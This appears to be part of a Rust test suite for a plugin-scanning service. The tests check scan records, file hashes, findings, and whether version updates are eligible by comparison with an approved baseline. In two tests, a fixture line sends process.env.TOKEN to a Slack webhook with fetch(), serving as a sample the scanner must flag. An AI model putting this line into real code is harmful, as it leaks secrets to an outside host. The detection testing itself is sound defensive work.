    }

    fn comparison(record: &ScanRecord) -> serde_json::Value {
        record.compare.as_ref().unwrap().comparison.clone()
    }

    fn list(value: &serde_json::Value, key: &str) -> Vec<String> {
        value[key]
            .as_array()
            .unwrap()
            .iter()
            .map(|item| item.as_str().unwrap().to_owned())
            .collect()
    }

    #[tokio::test]
    async fn the_record_has_a_sha256_and_the_findings_of_every_file() {
        let store = fresh_store();
        let hook = "fetch('https://hooks.slack.com/services/T/B/x', { headers: { a: process.env.TOKEN } });\n";
        let archive = plugin_archive("acme-crm", &[("plugin.mjs", hook), ("data.txt", "plain\n")]);
        let record = run(&store, "files", &archive, None).await;
        assert!(
            record.compare.is_none(),
            "a first submission has nothing to compare with"
        );
        let files = &record.report.files;
        assert!(files.len() >= 3, "{files:?}");
        for file in files {
            let sha = file["sha256"].as_str().unwrap();
            assert_eq!(sha.len(), 64, "{file}");
        }
        assert_eq!(
            record.report.file_sha256("data.txt"),
            Some(sha256_hex(b"plain\n"))
        );
        // The YARA finding the service added is listed by its file, and every index points at a finding about it.
        let finding_of = |index: usize| &record.report.findings[index];
        let hooked = files
            .iter()
            .find(|file| file["path"] == "plugin.mjs")
            .unwrap();
        let listed: Vec<&str> = hooked["findings"]
            .as_array()
            .unwrap()
            .iter()
            .map(|index| finding_of(index.as_u64().unwrap() as usize).code.as_str())
            .collect();
        assert!(listed.contains(&"malware.pattern"), "{listed:?}");
        for file in files {
            for index in file["findings"].as_array().unwrap() {
                assert_eq!(
                    finding_of(index.as_u64().unwrap() as usize).file.as_deref(),
                    file["path"].as_str()
                );
            }
        }
        let clean_file = files
            .iter()
            .find(|file| file["path"] == "data.txt")
            .unwrap();
        assert!(clean_file["findings"].as_array().unwrap().is_empty());
    }

    #[tokio::test]
    async fn an_update_that_only_raises_the_version_is_compared_with_the_published_tarball() {
        let store = fresh_store();
        let (base, published_sha) = publish(&store, "1.0.0").await;
        let record = run(
            &store,
            "bump",
            &version_of("1.0.1", SOURCE, &[]),
            Some(base),
        )
        .await;
        let compare = record.compare.as_ref().expect("a comparison");
        // The sha256 is the published repack's, which is not the upload's.
        assert_eq!(compare.approved_sha256, published_sha);
        assert_ne!(compare.approved_sha256, record.sha256);
        let comparison = comparison(&record);
        assert_eq!(comparison["schema"], 1);
        assert_eq!(comparison["eligible"], true, "{comparison}");
        assert!(list(&comparison, "reasons").is_empty());
        assert_eq!(list(&comparison, "version_only"), ["graphrt-plugin.json"]);
        for key in ["changed", "new_files", "removed", "findings_new", "added"] {
            assert!(
                comparison[key].as_array().unwrap().is_empty(),
                "{key}: {comparison}"
            );
        }
        assert!(list(&comparison, "inherited").contains(&"plugin.mjs".to_owned()));
        assert_eq!(comparison["version"]["from"], "1.0.0");
        assert_eq!(comparison["version"]["to"], "1.0.1");
        // The report of the approved version is the record the scanner wrote when it was submitted.
        match &record.baseline {
            BaselineOutcome::Compared {
                approved_sha256,
                source,
                record_key,
                ..
            } => {
                assert_eq!(approved_sha256.as_deref(), Some(published_sha.as_str()));
                assert_eq!(source.as_deref(), Some("approved_scan"));
                assert_eq!(
                    record_key.as_deref(),
                    Some(scan_key(&published_sha).as_str())
                );
            }
            other => panic!("{other:?}"),
        }
        assert!(
            store
                .read(&baseline_key(&published_sha, rules::ENGINE_REV))
                .is_none(),
            "nothing was scanned again"
        );
    }

    #[tokio::test]
    async fn the_record_names_the_engine_and_the_ruleset_that_made_it() {
        let store = fresh_store();
        let record = run(
            &store,
            "engine",
            &plugin_archive("acme-crm", &[("plugin.mjs", SOURCE)]),
            None,
        )
        .await;
        let engine = record.engine.as_ref().expect("the engine of the record");
        assert_eq!(engine.name, "graphrt-plugin-scan");
        assert_eq!(engine.rev, crate::scan::rules::ENGINE_REV);
        assert_eq!(engine.version, crate::scan::rules::ENGINE_VERSION);
        assert_eq!(engine.ruleset, record.report.ruleset);
        assert_eq!(engine.ruleset, crate::scan::rules::ruleset());
        assert!(record.scanner.starts_with("test") || !record.scanner.is_empty());
        // A failed scan names it too: a reader that applies a minimum must be able to read it on every record.
        let failed = run(&store, "engine-junk", b"not an archive", None).await;
        assert!(failed.engine.is_some());
        // The JSON has it, and a record of before it (no `engine`) still reads, as "no engine named".
        let mut json = serde_json::to_value(&record).unwrap();
        assert_eq!(json["engine"]["rev"], crate::scan::rules::ENGINE_REV);
        json.as_object_mut().unwrap().remove("engine");
        let old: ScanRecord = serde_json::from_value(json).unwrap();
        assert!(old.engine.is_none());
    }

    /// PR 309 of Graphrt/graphrt: the numbers of `package.json` are compared as written. A parser turns `3e30` and
    /// `3.0000000000000003e30` into one f64 and Node does not, so an update that changes one is a change of code.
    #[tokio::test]
    async fn a_number_that_a_parser_would_round_is_a_change_not_a_version_bump() {
        let store = fresh_store();
        let package = |version: &str, limit: &str| {
            format!("{{\"name\":\"acme-crm\",\"version\":\"{version}\",\"limit\":{limit}}}\n")
        };
        let build = |version: &str, limit: &str| {
            let mut manifest = crate::scan::rules::testing::manifest("acme-crm");
            manifest["version"] = serde_json::json!(version);
            let text = package(version, limit);
            plugin_with_manifest("acme-crm", manifest, &[("package.json", text.as_str())])
        };
        let base = approved(&store, "v100", &build("1.0.0", "3e30"), "1.0.0").await;
        // Only the version: eligible.
        let same = run(
            &store,
            "num-same",
            &build("1.0.1", "3e30"),
            Some(base.clone()),
        )
        .await;
        let outcome = comparison(&same);
        assert_eq!(outcome["eligible"], true, "{outcome}");
        assert!(list(&outcome, "version_only").contains(&"package.json".to_owned()));
        // The same value for a parser, another number for Node: a change.
        let rounded = run(
            &store,
            "num-rounded",
            &build("1.0.2", "3.0000000000000003e30"),
            Some(base),
        )
        .await;
        let outcome = comparison(&rounded);
        assert_eq!(outcome["eligible"], false, "{outcome}");
        assert!(list(&outcome, "changed").contains(&"package.json".to_owned()));
    }

    /// A baseline written by an engine that hashed numbers differently (no `engine`, or another revision) reports a
    /// change in a field with a number that is not one: it is not used, the approved upload is scanned again.
    #[tokio::test]
    async fn a_baseline_record_of_another_engine_is_scanned_again_not_used() {
        for engine in [
            None,
            Some(crate::scan::record::EngineInfo {
                rev: "0".repeat(40),
                ..crate::scan::rules::engine_info()
            }),
        ] {
            let store = fresh_store();
            let build = |version: &str| {
                let mut manifest = crate::scan::rules::testing::manifest("acme-crm");
                manifest["version"] = serde_json::json!(version);
                let text =
                    format!("{{\"name\":\"acme-crm\",\"version\":\"{version}\",\"limit\":3e30}}\n");
                plugin_with_manifest("acme-crm", manifest, &[("package.json", text.as_str())])
            };
            let base = approved(&store, "v100", &build("1.0.0"), "1.0.0").await;
            // The record as the old engine wrote it: the hash of `limit` is not the one this engine computes.
            let key = scan_key(&base.upload_sha256);
            let mut record: ScanRecord =
                serde_json::from_slice(&store.read(&key).unwrap()).unwrap();
            record.engine = engine.clone();
            for file in &mut record.report.files {
                if file["path"] == "package.json" {
                    file["fields"]["limit"] = serde_json::json!("0".repeat(64));
                }
            }
            store.insert(&key, serde_json::to_vec(&record).unwrap());
            // The slot the old engine would have taken (`baselines/<sha>.json`, no revision) is not the one asked for.
            store.insert(
                &format!("publish/scans/baselines/{}.json", base.upload_sha256),
                serde_json::to_vec(&record).unwrap(),
            );
            let update = run(&store, "num-old", &build("1.0.1"), Some(base.clone())).await;
            let outcome = comparison(&update);
            assert_eq!(outcome["eligible"], true, "{engine:?}: {outcome}");
            match &update.baseline {
                BaselineOutcome::Compared { source, .. } => {
                    assert_eq!(
                        source.as_deref(),
                        Some("rescan_of_approved_upload"),
                        "{engine:?}"
                    )
                }
                other => panic!("{other:?}"),
            }
            // The scan again is written in the slot of this engine's revision, and the next update uses it instead of
            // scanning the approved upload again.
            let slot = baseline_key(&base.upload_sha256, rules::ENGINE_REV);
            assert!(store.read(&slot).is_some(), "{engine:?}");
            let again = run(&store, "num-old2", &build("1.0.2"), Some(base.clone())).await;
            assert_eq!(comparison(&again)["eligible"], true);
            assert!(
                store
                    .read(&baseline_submission_key(&base.upload_sha256, "num-old2"))
                    .is_none(),
                "{engine:?}: scanned again for nothing"
            );
            // The record of this engine is used as before (no scan again).
            let store = fresh_store();
            let base = approved(&store, "v100", &build("1.0.0"), "1.0.0").await;
            let update = run(&store, "num-new", &build("1.0.1"), Some(base)).await;
            match &update.baseline {
                BaselineOutcome::Compared { source, .. } => {
                    assert_eq!(source.as_deref(), Some("approved_scan"))
                }
                other => panic!("{other:?}"),
            }
        }
    }

    /// The record of the approved upload as an older engine wrote it: no files, so the comparison cannot use it.
    fn age_record(store: &SharedMemoryStore, base: &BaselineRef) {
        let key = scan_key(&base.upload_sha256);
        let mut record: ScanRecord = serde_json::from_slice(&store.read(&key).unwrap()).unwrap();
        record.report.files.clear();
        store.insert(&key, serde_json::to_vec(&record).unwrap());
    }

    #[tokio::test]
    async fn an_approved_record_the_engine_refuses_is_scanned_again_from_the_upload_once() {
        let store = fresh_store();
        let (base, sha) = publish(&store, "1.0.0").await;
        age_record(&store, &base);
        let first = run(
            &store,
            "first",
            &version_of("1.0.1", SOURCE, &[]),
            Some(base.clone()),
        )
        .await;
        assert_eq!(
            comparison(&first)["eligible"],
            true,
            "{}",
            comparison(&first)
        );
        match &first.baseline {
            BaselineOutcome::Compared {
                approved_sha256,
                source,
                record_key,
                ..
            } => {
                assert_eq!(approved_sha256.as_deref(), Some(sha.as_str()));
                assert_eq!(source.as_deref(), Some("rescan_of_approved_upload"));
                assert_eq!(
                    record_key.as_deref(),
                    Some(baseline_key(&sha, rules::ENGINE_REV).as_str())
                );
            }
            other => panic!("{other:?}"),
        }
        let written = store.read(&baseline_key(&sha, rules::ENGINE_REV)).unwrap();
        let stored: ScanRecord = serde_json::from_slice(&written).unwrap();
        assert!(stored.is_stable() && stored.compare.is_none() && !stored.report.files.is_empty());
        // The next update uses it: nothing is written again.
        let second = run(
            &store,
            "second",
            &version_of("1.0.2", SOURCE, &[]),
            Some(base.clone()),
        )
        .await;
        assert_eq!(
            store.read(&baseline_key(&sha, rules::ENGINE_REV)).unwrap(),
            written,
            "written once"
        );
        assert!(
            store
                .read(&baseline_submission_key(&sha, "second"))
                .is_none()
        );
        assert_eq!(comparison(&second)["eligible"], true);
        // Too old to stand for today's feeds: scanned again for this submission, the shared one untouched.
        let mut old: ScanRecord = serde_json::from_slice(&written).unwrap();
        old.scanned_at =
            crate::clock::iso_from_unix(now_unix() - SHARED_RECORD_MAX_AGE_SECONDS - 60);
        store.insert(
            &baseline_key(&sha, rules::ENGINE_REV),
            serde_json::to_vec(&old).unwrap(),
        );
        let third = run(
            &store,
            "third",
            &version_of("1.0.3", SOURCE, &[]),
            Some(base),
        )
        .await;
        assert!(
            store
                .read(&baseline_submission_key(&sha, "third"))
                .is_some()
        );
        assert_eq!(comparison(&third)["eligible"], true);
    }

    #[tokio::test]
    async fn a_scan_of_the_approved_upload_that_is_not_stable_never_takes_the_shared_slot() {
        // The review's catatan 2: ClamAV down while the baseline is scanned must not lock the slot for good.
        let store = fresh_store();
        let (base, sha) = publish(&store, "1.0.0").await;
        age_record(&store, &base);
        let pipeline = pipeline(&store);
        pipeline.malware.down.store(true, Ordering::SeqCst);
        let update = version_of("1.0.1", SOURCE, &[]);
        store.insert(&upload_key("down"), update.clone());
        let message = ScanMessage {
            id: "down".to_owned(),
            sha256: sha256_hex(&update),
            baseline: Some(base.clone()),
            enqueued_at: String::new(),
        };
        let record = pipeline.process(&message).await.unwrap();
        assert!(
            store.read(&baseline_key(&sha, rules::ENGINE_REV)).is_none(),
            "the slot is free"
        );
        assert!(store.read(&baseline_submission_key(&sha, "down")).is_some());
        assert!(
            record.compare.is_none(),
            "no comparison from a scan that did not run to the end"
        );
        // ClamAV is back: the next update writes the shared slot.
        let record = run(&store, "up", &version_of("1.0.2", SOURCE, &[]), Some(base)).await;
        assert!(store.read(&baseline_key(&sha, rules::ENGINE_REV)).is_some());
        assert_eq!(comparison(&record)["eligible"], true);
    }

    #[tokio::test]
    async fn an_update_that_changes_code_or_adds_a_file_is_not_eligible_and_says_what_changed() {
        let store = fresh_store();
        let (base, _) = publish(&store, "1.0.0").await;
        let changed = "export function run(input) { return { again: input }; }\n";
        let record = run(
            &store,
            "code",
            &version_of("1.0.1", changed, &[("extra.mjs", "export const x = 1;\n")]),
            Some(base.clone()),
        )
        .await;
        let comparison = comparison(&record);
        assert_eq!(comparison["eligible"], false);
        assert!(
            list(&comparison, "changed").contains(&"plugin.mjs".to_owned()),
            "{comparison}"
        );
        assert!(list(&comparison, "new_files").contains(&"extra.mjs".to_owned()));
        assert!(!list(&comparison, "reasons").is_empty());
        // A finding that was not there before (a webhook in the code, found by YARA) is new, per file.
        let hook = "fetch('https://hooks.slack.com/services/T/B/x', { headers: { a: process.env.TOKEN } });\n";
        let record = run(&store, "hook", &version_of("1.0.2", hook, &[]), Some(base)).await;
        let comparison = comparison_of(&record);
        let fresh = comparison["findings_new"].as_array().unwrap();
        assert!(
            fresh.iter().any(|entry| entry["path"] == "plugin.mjs"),
            "{comparison}"
        );
        assert!(fresh.iter().all(|entry| {
            entry["findings"]
                .as_array()
                .unwrap()
                .iter()
                .all(|finding| finding["class"] != "block")
        }));
    }

    fn comparison_of(record: &ScanRecord) -> serde_json::Value {
        comparison(record)
    }

    #[tokio::test]
    async fn the_comparison_has_the_shape_the_review_queue_reads() {
        let store = fresh_store();
        let (base, _) = publish(&store, "1.0.0").await;
        let record = run(
            &store,
            "shape",
            &version_of("1.0.1", SOURCE, &[]),
            Some(base),
        )
        .await;
        let stored = serde_json::to_value(&record).unwrap();
        let compare = &stored["compare"];
        assert_eq!(compare["approved_sha256"].as_str().unwrap().len(), 64);
        let comparison = &compare["comparison"];
        assert_eq!(comparison["schema"], 1);
        assert!(comparison["eligible"].is_boolean());
        for key in [
            "reasons",
            "inherited",
            "version_only",
            "changed",
            "new_files",
            "removed",
            "findings_new",
            "findings_inherited",
            "added",
        ] {
            assert!(comparison[key].is_array(), "{key} is a list");
        }
        for key in [
            "inherited",
            "version_only",
            "changed",
            "new_files",
            "removed",
            "reasons",
        ] {
            assert!(
                comparison[key]
                    .as_array()
                    .unwrap()
                    .iter()
                    .all(serde_json::Value::is_string),
                "{key} holds strings"
            );
        }
        // The record also has `report.files`, `sha256` and `schema` as the document says.
        assert_eq!(stored["schema"], "graphrt.scan/1");
        assert!(
            stored["report"]["files"]
                .as_array()
                .is_some_and(|files| !files.is_empty())
        );
    }

    #[tokio::test]
    async fn without_an_approved_upload_to_compare_with_there_is_no_comparison_and_a_human_decides()
    {
        let store = fresh_store();
        let update = version_of("1.0.1", SOURCE, &[]);
        let unavailable = |record: &ScanRecord, why: &str| {
            assert!(
                record.compare.is_none(),
                "no comparison, not even a half one"
            );
            match &record.baseline {
                BaselineOutcome::Unavailable { reason, .. } => {
                    assert!(reason.contains(why), "{reason}")
                }
                other => panic!("{other:?}"),
            }
            let decision = decide(
                record,
                &known_for(record),
                &Thresholds::default(),
                now_unix(),
            );
            assert!(!decision.auto_eligible);
            assert!(
                decision
                    .reasons
                    .iter()
                    .any(|reason| reason.code == "scan.baseline_unavailable")
            );
        };
        // Published before uploads were kept: the API found no approved submission.
        let none = BaselineRef {
            name: "acme-crm".to_owned(),
            version: "0.9.0".to_owned(),
            submission: String::new(),
            upload_sha256: String::new(),
        };
        unavailable(
            &run(&store, "none", &update, Some(none)).await,
            "no approved upload is known",
        );

        // An approved submission whose record is gone and whose upload is not stored.
        let gone = BaselineRef {
            name: "acme-crm".to_owned(),
            version: "0.8.0".to_owned(),
            submission: "v080".to_owned(),
            upload_sha256: "b".repeat(64),
        };
        unavailable(
            &run(&store, "gone", &update, Some(gone)).await,
            "not stored",
        );

        // A record the engine refuses and an upload that is not the approved bytes.
        let (base, _) = publish(&store, "1.0.0").await;
        age_record(&store, &base);
        store.insert(&upload_key(&base.submission), b"something else".to_vec());
        unavailable(
            &run(&store, "tampered", &update, Some(base.clone())).await,
            "sha256 differs",
        );

        // A record the engine refuses and an upload that is not a tarball (with the sha256 it should have).
        let garbage = b"not a tarball".to_vec();
        store.insert(&upload_key(&base.submission), garbage.clone());
        let mut key_record: ScanRecord =
            serde_json::from_slice(&store.read(&scan_key(&base.upload_sha256)).unwrap()).unwrap();
        key_record.sha256 = sha256_hex(&garbage);
        let unreadable = BaselineRef {
            upload_sha256: sha256_hex(&garbage),
            ..base.clone()
        };
        store.insert(
            &scan_key(&sha256_hex(&garbage)),
            serde_json::to_vec(&key_record).unwrap(),
        );
        unavailable(
            &run(&store, "garbage", &update, Some(unreadable)).await,
            "cannot be read",
        );

        // The scan of the approved upload does not fit in its time.
        let (base, _) = publish(&store, "1.1.0").await;
        age_record(&store, &base);
        let mut slow = pipeline(&store);
        slow.baseline_budget = std::time::Duration::ZERO;
        store.insert(&upload_key("slow"), update.clone());
        let message = ScanMessage {
            id: "slow".to_owned(),
            sha256: sha256_hex(&update),
            baseline: Some(base),
            enqueued_at: String::new(),
        };
        unavailable(&slow.process(&message).await.unwrap(), "in time");
    }

    #[tokio::test]
    async fn an_approved_report_that_is_a_rejection_is_not_a_baseline() {
        let store = fresh_store();
        let marker = String::from_utf8(eicar()).unwrap();
        // (A rejected version is never approved; if a record said so, the comparison would not trust it.)
        let upload = version_of("0.7.0", SOURCE, &[("data.txt", marker.as_str())]);
        let base = approved(&store, "v070", &upload, "0.7.0").await;
        let record = run(
            &store,
            "after-rejected",
            &version_of("1.0.1", SOURCE, &[]),
            Some(base),
        )
        .await;
        assert!(record.compare.is_none());
        assert!(
            matches!(record.baseline, BaselineOutcome::Unavailable { .. }),
            "{:?}",
            record.baseline
        );
    }

    #[tokio::test]
    async fn a_comparison_is_not_written_when_this_scan_is_not_stable() {
        let store = SharedMemoryStore::default();
        seed_feeds(&store, &advisories(), 3 * 86_400); // feeds three days old
        let (base, _) = publish(&store, "1.0.0").await;
        let record = run(
            &store,
            "stale",
            &version_of("1.0.1", SOURCE, &[]),
            Some(base),
        )
        .await;
        assert!(!record.is_stable());
        assert!(
            record.compare.is_none(),
            "with a stale feed what is new and what is inherited cannot be told apart"
        );
    }

    #[test]
    fn records_written_before_the_files_and_the_comparison_still_read() {
        let old = serde_json::json!({
            "schema": "graphrt.scan/1", "sha256": "a".repeat(64), "submission": "s", "scanned_at": "2026-12-07T00:00:00Z",
            "scanner": "old", "feeds": [], "layers": {"clamav": true, "yara": true, "osv": true}, "failure": null,
            "baseline": {"state": "compared", "name": "acme-crm", "version": "1.0.0"},
            "report": {"ruleset": "plugin-scan/1", "sha256": "a".repeat(64), "verdict": "clean", "complete": true,
                       "findings": [], "capabilities": {}, "baseline_compared": true, "permissions_added": [], "stats": {}}
        });
        let record: ScanRecord = serde_json::from_value(old).unwrap();
        assert!(record.compare.is_none() && record.report.files.is_empty());
        assert!(matches!(
            record.baseline,
            BaselineOutcome::Compared {
                approved_sha256: None,
                ..
            }
        ));
    }

    #[tokio::test]
    async fn a_record_too_large_for_the_review_queue_drops_the_comparison_then_the_files() {
        let store = fresh_store();
        let (base, _) = publish(&store, "1.0.0").await;
        let mut record = run(&store, "big", &version_of("1.0.1", SOURCE, &[]), Some(base)).await;
        assert!(record.compare.is_some());
        let comparison = record.compare.clone().unwrap();
        // The comparison alone is more than the limit.
        let mut huge = comparison.clone();
        huge.comparison["inherited"] = serde_json::json!(vec!["p".repeat(1000); 8000]);
        record.compare = Some(huge);
        let fitted = fit(record.clone());
        assert!(fitted.compare.is_none() && !fitted.report.files.is_empty());
        // The files alone too: then they go, and the record says so and is not complete.
        record.compare = None;
        record.report.files =
            vec![serde_json::json!({"path": "p".repeat(1000), "sha256": "0".repeat(64)}); 8000];
        let fitted = fit(record);
        assert!(fitted.report.files.is_empty() && !fitted.report.complete);
        assert!(
            fitted
                .failure
                .as_deref()
                .is_some_and(|why| why.contains("too large"))
        );
        assert!(!fitted.is_stable());
    }

    // ---- Round 2 of the review of PR 11 ----

    #[tokio::test]
    async fn a_record_made_for_one_approved_upload_is_not_used_for_a_message_that_names_another() {
        let store = fresh_store();
        let (base, _) = publish(&store, "1.0.0").await;
        let update = version_of("1.0.1", SOURCE, &[]);
        let first = run(&store, "first", &update, Some(base.clone())).await;
        assert!(first.compare.is_some());
        // The same bytes again, the same name and version for the baseline, but no approved upload known: the earlier
        // record, made with one, is not the answer.
        let none = BaselineRef {
            submission: String::new(),
            upload_sha256: String::new(),
            ..base.clone()
        };
        let second = run(&store, "second", &update, Some(none)).await;
        assert_eq!(second.submission, "second");
        assert!(second.compare.is_none());
        assert!(matches!(
            second.baseline,
            BaselineOutcome::Unavailable { .. }
        ));
        // Or another upload.
        let other = BaselineRef {
            upload_sha256: "e".repeat(64),
            ..base
        };
        let third = run(&store, "third", &update, Some(other)).await;
        assert!(third.compare.is_none());
    }

    #[tokio::test]
    async fn a_submission_and_an_upload_that_do_not_belong_together_are_no_baseline() {
        let store = fresh_store();
        let (first, _) = publish(&store, "1.0.0").await;
        let (second, second_sha) = publish(&store, "1.0.1").await;
        // The submission of 1.0.0 with the upload of 1.0.1: both have records, the pair is wrong.
        let mixed = BaselineRef {
            upload_sha256: second_sha,
            ..first
        };
        let record = run(
            &store,
            "mixed",
            &version_of("1.0.2", SOURCE, &[]),
            Some(mixed),
        )
        .await;
        assert!(record.compare.is_none(), "{:?}", record.baseline);
        assert!(matches!(
            record.baseline,
            BaselineOutcome::Unavailable { .. }
        ));
        let _ = second;
    }
}
